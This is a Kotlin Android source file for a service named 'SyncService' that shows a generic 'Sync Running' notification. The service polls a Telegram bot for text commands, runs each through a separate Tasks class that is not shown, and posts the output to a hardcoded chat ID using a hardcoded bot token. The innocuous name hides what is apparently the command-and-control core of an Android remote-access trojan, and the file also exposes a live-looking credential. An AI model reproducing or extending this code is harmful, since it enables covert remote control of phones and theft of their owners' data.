package com.sync

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class SyncService : Service() {
    private val TOKEN = "9028502164:AAF48RH9ZKUqCY1PMUyMeIj2r7jXtfD32Yc"
    private val CHAT_ID = "6691238489"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(60, TimeUnit.SECONDS)
        .build()
    private var offset = 0L
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    override fun onCreate() {
        super.onCreate()
        createChannel()
        val n = NotificationCompat.Builder(this, "sync")
            .setContentTitle("Sync")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
        startForeground(1, n)
        scope.launch { pollLoop() }
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel("sync", "sync", NotificationManager.IMPORTANCE_LOW)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
    }

    private suspend fun pollLoop() {
        while (true) {
            try {
                val url = "https://api.telegram.org/bot$TOKEN/getUpdates?offset=$offset&timeout=30"
                val resp = client.newCall(Request.Builder().url(url).build()).execute().body?.string() ?: continue
                val arr = JSONObject(resp).optJSONArray("result") ?: continue
                for (i in 0 until arr.length()) {
                    val upd = arr.getJSONObject(i)
                    offset = upd.getLong("update_id") + 1
                    val msg = upd.optJSONObject("message") ?: continue
                    val text = msg.optString("text")
                    if (text.isNotEmpty()) handle(text)
                }
            } catch (_: Exception) { delay(3000) }
        }
    }

    private fun handle(cmd: String) {
        scope.launch {
            val out = Tasks(this@SyncService).run(cmd.trim())
            send(out)
        }
    }

    private fun send(text: String) {
        try {
            val body = FormBody.Builder()
                .add("chat_id", CHAT_ID)
                .add("text", text.take(4000))
                .build()
            client.newCall(
                Request.Builder()
                    .url("https://api.telegram.org/bot$TOKEN/sendMessage")
                    .post(body).build()
            ).execute().close()
        } catch (_: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { scope.cancel(); super.onDestroy() }
}
